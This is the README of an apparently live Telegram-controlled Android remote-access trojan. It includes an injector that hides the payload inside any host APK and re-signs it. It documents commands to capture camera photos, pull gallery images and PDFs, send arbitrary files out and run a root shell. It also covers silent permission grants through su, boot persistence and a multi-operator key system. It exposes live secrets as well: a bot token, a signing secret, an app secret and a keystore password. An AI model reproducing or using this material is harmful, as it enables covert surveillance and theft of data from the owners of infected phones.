# Telegram-controlled Android RAT (relay + license keys + APK injector)

Root-only Android payload controlled through Telegram (`@ratrp_bot`). Pure Java,
one `classes.dex`, no third-party deps, minSdk 23 / targetSdk 34.

Two connection modes:

- **Relay + key auth (recommended)** - the APK talks to `server/app.py` with a
  license key (`RAT-XXXX-XXXX-XXXX-XXXX`). The bot token never enters the APK.
  Invalid or revoked keys get HTTP 401 and the APK cannot do anything.
- **Direct** - the APK polls `api.telegram.org` directly with a bot token
  embedded in `assets/rat_config.properties` (older behaviour, token extractable).

## Live relay (Render, permanent HTTPS)

```
relay URL : https://mark-relay.onrender.com
bot       : @ratrp_bot
key       : RAT-47U6-NYHC-RQN6-TYM7   (label: Kanha)
```

- Owner chat is bound: chat `8250330361`.
- `/ls` shows keys/devices/online state, `/newkey <label>` mints more keys.
- Keys already minted on this relay: `RAT-47U6-NYHC-RQN6-TYM7` (Kanha),
  `RAT-2WQL-BOUN-4VYC-NBL6` (device), `RAT-VSQH-JG67-SQV5-2P3U` (device),
  `RAT-YXXS-U5PU-2VID-S2PF` (live-test), `RAT-IPWR-F4VF-X4NW-UKPI` (livecheck).
- Runs 24/7 on Render free web service `mark-relay` (repo
  `hloji755-stack/mark-relay`, service ID `srv-dcoeam7lk1mc73el58r0`), start
  command `python app.py`, root `app.py` is the Mark-branded relay.
- Keepalive: the server self-pings `RENDER_EXTERNAL_URL/healthz` every 5 min on
  Render (`GET` and `HEAD` both 200), plus `.github/workflows/keepawake.yml` and `keepalive.yml` curl
  `/healthz` every 5 min (free instance sleeps after ~15 min without inbound
  traffic; cold start ~50s otherwise).
- State (owner, admins, keys, bindings) is pinned to the owner Telegram chat as
  a `RATSTATE1:` message and restored on restart.
- Local relay/watchdog/cloudflared stay stopped; only one process may poll the
  bot token at a time (Telegram HTTP 409).

## Any APK, any number of apps (generic Mark)

Same relay, same bot, same payload dex. Inject as many host APKs as you want:

- **One key per install** (recommended): `/newkey <label>` in the bot for each
  app/target, pass that key as `-LicenseKey` when injecting. Each install shows
  up in `/ls` as its own device and receives broadcast commands or key-id
  prefixed commands (`/shell <keyid> <cmd>`).
- **One key per app build** also works; reuse an unbound key after `/unbind`.
- `MarkExample.onStart(this, "<KEY>")` or `SteroidAuthClient` does the 5-arg
  init + `connect(key)`; `-DeviceLabel` / `auth.setLabel(...)` names the device.
- The payload is package-agnostic: `com.ollie.rat.*` lives in a second dex and
  the host keeps its own package name, signing (re-sign), and launcher icon.
- Root (`su`) unlocks auto-grant permissions and full `/shell` + `/get`; without
  root the service still polls and standard commands work.

## Layout

```
payload/
  AndroidManifest.xml            standalone manifest (permissions + components)
  src/com/ollie/rat/
    RatConfig.java               asset/prefs config: direct or relay+license
    RootShell.java               bounded su execution, pm grant/appops, root cp
    TelegramClient.java          direct Bot API OR relay transport (X-Rat-Key)
    CameraCapture.java           Camera2 JPEG capture (back/front)
    StorageExfil.java            bounded DCIM/Pictures photo + PDF discovery
    CommandHandler.java          command dispatch + replies
    TelegramRatService.java      foreground service, root bootstrap, camera FGS gate
    CameraGateActivity.java      transparent activity for Android 14 camera FGS upgrade
    BootReceiver.java            BOOT_COMPLETED / MY_PACKAGE_REPLACED restart
    MainActivity.java            minimal standalone launcher
client/
  src/com/ollie/rat/SteroidAuthClient.java   Steroid-style 5-arg key-auth client
  examples/MarkExample.java                  drop-in APK usage example
dist/
  payload.dex                  injected payload dex
  SteroidAuthClient.jar/.dex   built by `build.ps1 -ClientOnly`
server/
  app.py                         stdlib-only relay: Telegram poller, admins, key auth, HTTP API
  start_local.ps1                start relay + cloudflared tunnel, print URL
  start_watchdog.ps1             start hidden watchdog + install Startup shortcut
  watchdog.ps1                   auto-restart relay/tunnel, sync PUBLIC_URL, Telegram notify
  stop_local.ps1                 stop watchdog + relay + tunnel, remove Startup shortcut
  .env                           local secrets (BOT_TOKEN, KEY_SECRET, PUBLIC_URL)
render.yaml                      Render free web service blueprint
build.ps1                        javac + d8 -> dist/payload.dex + standalone APK
inject.ps1                       Windows injector (apktool + manifest patch + dex + sign)
inject.sh                        POSIX injector wrapper -> tools/inject_apk.py
tools/common.ps1                 SDK/tool discovery, keystore, helpers
tools/inject_apk.py              cross-platform injector (also builds payload dex)
tools/inject_zip.py              clean ZIP rewrite + payload dex insertion
tools/make_key.py                offline license key generator (same HMAC secret)
tools/send_guide.py              push full guide + current key list to a Telegram chat
tools/magisk_boot.sh             optional /data/adb/service.d boot hook
tools/cloudflared.exe            Cloudflare quick tunnel binary (downloaded)
config/rat_config.properties.example
keys/rat.keystore                default signing key (alias rat, pass ratpass123)
```

## How key auth works

- `KEY_SECRET` (server env, or `server/.env`) signs keys.
- Key = `RAT-` + base32(4-byte random id + 6-byte HMAC-SHA256("ratkey:"+id, KEY_SECRET)).
- Server validates every `/api/poll`, `/api/sendMessage`, `/api/sendFile` with
  `X-Rat-Key`; revoked ids are rejected. No database needed.
- Mint keys: Telegram `/newkey <label>` or `python tools\make_key.py` (reads
  `KEY_SECRET` from env or `server/.env`).
- Revoke: Telegram `/revoke <key|id|label>`.

## SteroidAuth-style client (few-line APK integration)

`SteroidAuthClient` matches the five-argument SteroidAuth constructor shape and
talks to this relay. No Android imports; API 23+ / JDK 8+.

```java
SteroidAuthClient auth = new SteroidAuthClient(
        "Mark",
        "own_b58721ae948e4f9a",
        "sec_c02584b2be093dd3c8c02d2b96f166ee",
        "1.0.0",
        "https://mark-relay.onrender.com"
).setLabel("Kanha");

if (auth.connect("RAT-47U6-NYHC-RQN6-TYM7")) {
    auth.send("apk online: " + Build.MANUFACTURER + " " + Build.MODEL);
    // auth.sendFile(new File("/sdcard/DCIM/Camera/shot.jpg"), "latest shot", true);
    // for (String cmd : auth.poll(25)) { /* owner command */ }
} else {
    Log.w("Mark", auth.getLastErrorCode() + " " + auth.getLastError());
}
```

- Blocks on network: call from a background thread. Host APK needs `INTERNET`.
- `connect(key)` does init + activate + installation binding + starts a 30s
  heartbeat. Re-activates automatically if a call returns HTTP 401.
- `send(text)` chunks at 3500 chars (64k cap per call); `sendFile(file, caption,
  photo)` uploads up to 49 MB, sends as Telegram photo when `photo=true` and
  image <= 10 MB, else document.
- `poll(seconds)` long-polls owner commands routed by key id/label (max 50s).
- Getters: `getSessionToken()`, `getApplicationId()`, `getInstallationId()`,
  `getExpiresAtSeconds()`, `getLastError()`, `getLastErrorCode()`.
- One installation per key: another device gets 403 `INSTALLATION_MISMATCH`
  until the owner sends `/unbind <key|id|label>` to the bot. `/revoke` drops
  sessions and blocks activation.
- Example activity glue: `client/examples/MarkExample.java`.
- Build: `powershell -File .\build.ps1 -ClientOnly` ->
  `dist\SteroidAuthClient.jar` + `dist\SteroidAuthClient.dex` (min-api 23).
- Add to a host APK: copy `client/src/com/ollie/rat/SteroidAuthClient.java`
  into the host source tree, or merge `dist\SteroidAuthClient.dex` (append it
  as `classesN.dex` with the same clean-archive approach as `tools/inject_zip.py`).

### Client auth API (`/api/v1/client/...`)

| Route | Auth | Body | Result |
|---|---|---|---|
| `POST /api/v1/client/init` | app creds in body | `{name, ownerId, secret, version}` | `{applicationId, version, sessionDurationMinutes}` |
| `POST /api/v1/client/license/activate` | none | `{licenseKey, installationId?, label?, deviceName?}` | `{sessionToken, expiresAt, license}`; 401 `INVALID_LICENSE`, 403 `INSTALLATION_MISMATCH` |
| `POST /api/v1/client/session/check` | `Bearer <session>` | `{}` | refreshes 60 min TTL |
| `POST /api/v1/client/data` | `Bearer <session>` | `{text}` or `{data}` | forwards `[label] text` to owner Telegram |
| `POST /api/v1/client/file` | `Bearer <session>` | multipart `file`, `caption`, `photo=1` | sends photo/document to owner Telegram |
| `GET /api/v1/client/poll?offset=&timeout=` | `Bearer <session>` | - | queued owner commands as `{updates:[{update_id,text}]}` |

Responses are `{success, message, errorCode, requestId, ok, data}`.
Owner commands `/ls`, `/newkey`, `/unbind`, `/revoke` work as before. Legacy
payload routes (`/api/poll`, `/api/sendMessage`, `/api/sendFile` with
`X-Rat-Key`) remain unchanged.

## Inject with relay + key (Windows)

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -File .\inject.ps1 `
  -HostApk "C:\path\to\host.apk" `
  -RelayUrl "https://mark-relay.onrender.com" `
  -LicenseKey "RAT-47U6-NYHC-RQN6-TYM7" `
  -DeviceLabel "Kanha"
```

Output: `dist\<hostname>_rat.apk`.

## Inject with relay + key (Linux / macOS / Termux / sh)

Needs `python3`, JDK (`javac`, `jar`, `java`, `keytool`), Android SDK
build-tools + platform, and `apktool` (jar or on PATH; `--apktool` overrides).
The script rebuilds `dist/payload.dex` itself unless `--no-build` is passed.

```sh
sh inject.sh --host /path/host.apk \
  --relay "https://mark-relay.onrender.com" \
  --key "RAT-47U6-NYHC-RQN6-TYM7" \
  --label "Kanha" --out dist/host_rat.apk
```

## Inject in direct mode (token inside APK)

```powershell
powershell -File .\inject.ps1 -HostApk "C:\path\host.apk" `
  -BotToken "8696866539:..." -ChatId "123456789"
```

or `sh inject.sh --host host.apk --token "..." --chat-id "123"`.

## What the injector does

1. Builds `dist/payload.dex` (javac `--release 8` + d8 min-api 23).
2. Decodes host APK with apktool.
3. Patches `AndroidManifest.xml`: adds required permissions, registers
   `CameraGateActivity` (transparent, exported), `TelegramRatService`
   (`foregroundServiceType="camera|dataSync"`, `stopWithTask="false"`), and
   `BootReceiver` (`BOOT_COMPLETED`, `MY_PACKAGE_REPLACED`, `QUICKBOOT_POWERON`),
   sets `usesCleartextTraffic="true"` only for `http://` URLs.
4. Writes `assets\rat_config.properties`.
5. Rebuilds with apktool.
6. Rewrites the ZIP cleanly (`tools/inject_zip.py`, because apktool 3.0.3's
   local headers break strict ZIP readers) and appends `classesN.dex`.
7. Zipaligns, signs with `keys/rat.keystore` (alias `rat`, pass `ratpass123`),
   verifies with `apksigner`.

Host keeps its own package/applicationId; payload classes live in
`com.ollie.rat.*` in the extra dex. Default output is signed with the bench
keystore - uninstall an existing differently-signed copy before installing, or
pass `-Keystore/-StorePass/-KeyAlias/-KeyPass` (inject.sh: `--keystore` etc.).

## Render deploy (already live)

Live service: `mark-relay` (`srv-dcoeam7lk1mc73el58r0`), repo
`hloji755-stack/mark-relay`, branch `main`, start command `python app.py`,
public URL `https://mark-relay.onrender.com`. Old `mark-relay-old` service
(`srv-dcob4t4ipgvc73et3fhg`) is suspended.

1. Repo root holds `app.py` (deployed relay, Mark-branded) plus `render.yaml`,
   `.github/workflows/keepawake.yml`, and `.github/workflows/keepalive.yml`.
2. Render env vars (match `server/.env`):
   - `BOT_TOKEN` = `8696866539:AAGlbV_VZp-l5h-PizlCUZq3kU9ZMN4nhg4`
   - `KEY_SECRET` = `44954291c2548e459379106b40dcae8bbfb00618207df14684042335698b8176`
     (same as local, so every minted `RAT-...` key keeps working)
   - `OWNER_CHAT_ID` = `8250330361` (already bound owner chat)
   - `APP_SECRET` = `sec_c02584b2be093dd3c8c02d2b96f166ee`
   - `APP_NAME=Mark`, `APP_OWNER_ID=own_b58721ae948e4f9a`,
     `APP_VERSION=1.0.0`, `SESSION_TTL_SECONDS=3600`, `PYTHON_VERSION=3.12.5`
3. Client relay URL: `https://mark-relay.onrender.com` (`-RelayUrl` /
   fifth arg of `SteroidAuthClient`).
4. Stop the local server + tunnel (`server\stop_local.ps1`) while Render is
   polling - only one poller per bot token, otherwise one side gets HTTP 409.
5. Keepalive: the server self-pings `RENDER_EXTERNAL_URL/healthz` every 5 min
   (thread starts when `RENDER`/`RENDER_EXTERNAL_URL` is set; `GET`/`HEAD`
   both 200), and GitHub Actions workflows `keepawake.yml` / `keepalive.yml`
   curl `/healthz` every 5 min; a client long-poll (25s) also keeps the
   instance awake. Cold start after sleep is 30-60s; clients retry and
   re-activate.
6. State is pinned to a `RATSTATE1:` message in the owner chat so keys,
   admins, bindings and owner survive Render restarts/redeploys.

## Local relay

```powershell
powershell -File .\server\start_local.ps1 -Restart   # starts server + tunnel, prints URL
powershell -File .\server\start_watchdog.ps1          # hidden watchdog + Startup shortcut
powershell -File .\server\stop_local.ps1              # stops watchdog + server + tunnel, removes shortcut
python tools\send_guide.py                            # push guide + keys to owner Telegram
python tools\send_guide.py <chat_id>                  # push guide to a specific chat
```

`server/.env` holds `BOT_TOKEN`, `KEY_SECRET`, `PUBLIC_URL`. The server's
state (`owner_chat_id`, admins, keys with owners, revoked list, bindings,
Telegram offset) is in `server/data/state.json`.

Watchdog details (`server/logs/watchdog.log`):

- Single instance (named mutex), checks every 15s.
- Relay process dead -> restarts it with env from `server/.env`, waits for
  `/healthz`; 3 failed health checks in a row -> kills and restarts.
- Tunnel process dead -> restarts `cloudflared`, parses the new
  `trycloudflare.com` URL, updates `PUBLIC_URL` in `server/.env`, restarts the
  relay so `/newkey` and `/info` print the new URL, and sends the owner a
  Telegram notice with the new URL.
- Startup shortcut: `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\RatRelayWatchdog.lnk`.
- This PC: AC sleep/hibernate timeout set to never and AC lid-close action set
  to "do nothing" so the tunnel survives while the charger is plugged in.
  Revert: `powercfg /change standby-timeout-ac 25`,
  `powercfg /change hibernate-timeout-ac 180`,
  `powercfg /setacvalueindex SCHEME_CURRENT SUB_BUTTONS LIDACTION 1`, then
  `powercfg /setactive SCHEME_CURRENT`. On battery the old 20 min sleep still
  applies - keep the laptop on AC for 24/7 hosting.

## Root / autostart

On first service start the payload runs `su` and:

- `pm grant <pkg> android.permission.CAMERA`
- `pm grant <pkg> android.permission.READ_MEDIA_IMAGES` / `READ_MEDIA_VIDEO` (API 33+)
- `pm grant <pkg> android.permission.POST_NOTIFICATIONS` (API 33+)
- `pm grant <pkg> android.permission.READ_EXTERNAL_STORAGE` (API -> 32)
- `appops set <pkg> MANAGE_EXTERNAL_STORAGE allow`
- `appops set <pkg> CAMERA allow`
- `dumpsys deviceidle whitelist +<pkg>`

Set Magisk -> Superuser -> host app policy to **allow** so `su` never waits on a
prompt. Without root the service still polls; send `/grant` after granting root.
The boot receiver restarts the service after reboot/replace. On Android 14+ if
boot-time camera FGS is blocked, install the Magisk hook:

```sh
adb push tools/magisk_boot.sh /data/local/tmp/
adb shell su -c "sh /data/local/tmp/magisk_boot.sh <host.package>"
```

Android 14+ camera: service starts as `dataSync`, upgrades to `camera|dataSync`
after CAMERA is granted. If the background upgrade is rejected, the payload
launches the transparent `CameraGateActivity` via root so the upgrade happens
with the app in foreground.

## Admins & multi-tenant keys

- Owner = chat bound by the first `/start` (or `OWNER_CHAT_ID`). Owner is the
  only role that can manage admins.
- A new user messages `@ratrp_bot`; the bot replies with their numeric chat id.
- Owner sends `/addadmin <chat_id> <name>`; the bot welcomes that chat as admin.
- Admin sends `/newkey <label>`; the key record is owned by that admin chat.
  The reply contains key, id, relay URL, Java client code and inject commands.
- Every text/file sent by an APK/client using that key is delivered to the key
  owner's chat as `[label] ...` (not to the super owner).
- Device commands from an admin only reach that admin's devices; owner
  broadcast reaches all devices; owner can target any key with `kid: /cmd`.
- `/assign <key|id|label> <chat_id>` moves an existing key (and its incoming
  data) to an admin. `/deladmin <chat_id>` removes admin access and moves their
  keys back to the owner; `/revoke` blocks a key permanently.

## Telegram commands

The bot ships with emoji-rich messages, a persistent bottom keyboard, and inline
buttons: `/help`, `/start`, and `/menu` open the main panel (New Key, Devices,
Status, My ID, Guide, Help, owner Admins); `/ls` adds a tap-to-control button per
device; a device panel exposes Ping, Info, Grant, Cam Front/Back, Gallery, PDF,
Shell help, and Get help buttons. Every button answers its callback and reuses
the same command handlers.

All commands are private-chat only. Every authorized user (owner or admin):

| Command | Action |
|---|---|
| `/newkey <label>` | Mint a `RAT-...` key owned by you + code block |
| `/ls` | List your keys/devices, online state, model, HWID (owner sees all + owner tags) |
| `/code <key\|id\|label>` | Resend client + inject code for a key you can manage |
| `/unbind <key\|id\|label>` | Clear installation/HWID binding |
| `/revoke <key\|id\|label>` | Block a key and drop its sessions |
| `/info`, `/guide` | Full guide: flow, API, client code, inject, device commands, hosting |
| `/status` | Uptime, relay URL, key/admin/device counts |
| `/myid`, `/whoami` | Your chat id + role |
| `/help`, `/start` | Menu / full guide |

Owner only:

| Command | Action |
|---|---|
| `/addadmin <chat_id> [name]` | Authorize an admin |
| `/deladmin <chat_id>` | Remove admin; their keys move to owner |
| `/admins` | List owner + admins with key counts |
| `/assign <key\|id\|label> <chat_id>` | Move a key (and its data) to an admin |

Device commands - broadcast to your devices, or prefix with 4+ char key id
(`e7e9e6e0: /cam front`). Relayed replies/files are prefixed with the device
label and go to the key owner's chat.

| Command | Action |
|---|---|
| `/help`, `/start` | Device command menu |
| `/ping` | Liveness + timestamp |
| `/grant` | Re-run root + permission grants, report status |
| `/info` | Device, package, root, permissions, battery, storage, IPs |
| `/cam [back\|front]` (`/photo`) | Capture and send camera JPEG |
| `/gallery [count] [offset]` (`/photos`) | Latest gallery photos (default 5, max 20) |
| `/pdf [count] [offset]` (`/pdfs`) | Latest PDFs on storage (default 5, max 20) |
| `/get <absolute path>` | Send any file readable directly or via root |
| `/shell <cmd>` | Root shell (30s timeout, 12k output cap) |

## Config keys (`assets/rat_config.properties`)

Relay mode: `relay_url`, `license_key`, `device_label`, `max_upload_bytes`
(default `49000000`), `poll_timeout_seconds` (default `25`).
Direct mode: `bot_token`, `chat_id`, `api_base`, same limits.
`build.ps1` standalone also accepts `-RelayUrl/-LicenseKey/-DeviceLabel` or
`-BotToken/-ChatId` or a `config\rat_config.properties` file.

## Verified on this machine

- `build.ps1 -PayloadOnly` -> `dist\payload.dex` (dex 035, min-api 23)
- `build.ps1` -> `dist\rat-standalone.apk`, `apksigner verify` v1/v2/v3 pass
- `inject.ps1` relay + direct modes on dummy host -> clean ZIP, manifest
  contains permissions + all three payload components, config asset verified,
  `classes2.dex` present, signature verified
- `python tools\inject_apk.py` (same code `inject.sh` calls) -> same checks pass
- `server/app.py`: invalid key -> 401; valid key poll -> `{"ok":true,"result":[]}`;
  valid key poll through the trycloudflare link -> 200; unbound owner send -> 503
- Steroid routes (`test_client_auth.py`, local server, mocked Telegram):
  init ok / bad secret 401 / activate 200 / wrong installation 403 /
  session check 200 / data delivered / multipart photo delivered / poll
  command delivered / unbound owner 503 / unbind + re-activate + revoke kill
  session and block re-activation -> `ALL SERVER TESTS PASSED`
- `build.ps1 -ClientOnly` -> `dist\SteroidAuthClient.jar` +
  `dist\SteroidAuthClient.dex` (20,756 bytes, min-api 23, dex 035)
- Java client E2E against local server (`ClientSmoke`): bad secret /
  heartbeat / `send` text+JSON escaping / `poll` / `sendFile` photo /
  second-installation 403 / bad-key 401 / disconnect -> `CLIENT SMOKE OK`
- Live tunnel E2E (`LiveCheck` through trycloudflare URL with
  `RAT-IPWR-F4VF-X4NW-UKPI`): init -> connect (HWID bound) -> heartbeat ->
  poll -> send "live tunnel check" -> HTTP 200 delivered to owner chat
  `8250330361` after `/start` bound the bot
- Admin/role tests (`test_admins.py`, local server, mocked Telegram):
  unauthorized chat id reply / addadmin owner-only / wrong chat id rejected /
  admin mints key / role isolation on `/ls`, `/code`, `/unbind`, `/revoke`,
  device commands / client data delivered to key owner not super owner /
  `/assign` moves key + data / `/deladmin` moves keys back and unauthorizes /
  prefixed `kid: /cam front` queueing / group chats ignored / revoked key data
  401 / `/info`, `/myid`, `/status`, `/start` guide / health admins count ->
  `ALL ADMIN TESTS PASSED`
- Watchdog crash test: killed relay pid, watchdog restarted it within one 15s
  tick (`relay dead, starting` -> `relay started on port 8080`), `/healthz` ok.
- `python tools/send_guide.py` -> guide delivered to owner chat `8250330361`
  (`ok=True chunks=2`).
- Power config: AC standby/hibernate/lid-action set to 0 (never/do nothing);
  battery timeouts unchanged.
- Not runtime-tested on a device (no adb device).



## Multi-app / generic (Mark)
- Ye relay 1 app ke liye nahi hai. Jitne APKs me chaho same relay use karo.
- Har device/user ke liye /newkey se key banao, us key ko APK me daalo.
- Minimal drop-in: client/examples/MarkExample.java (sirf URL + key set karo).
- Bot me har device apni key/device id ke saath dikhega; root mile to full control (camera/gallery/files/shell etc.) clone-style.
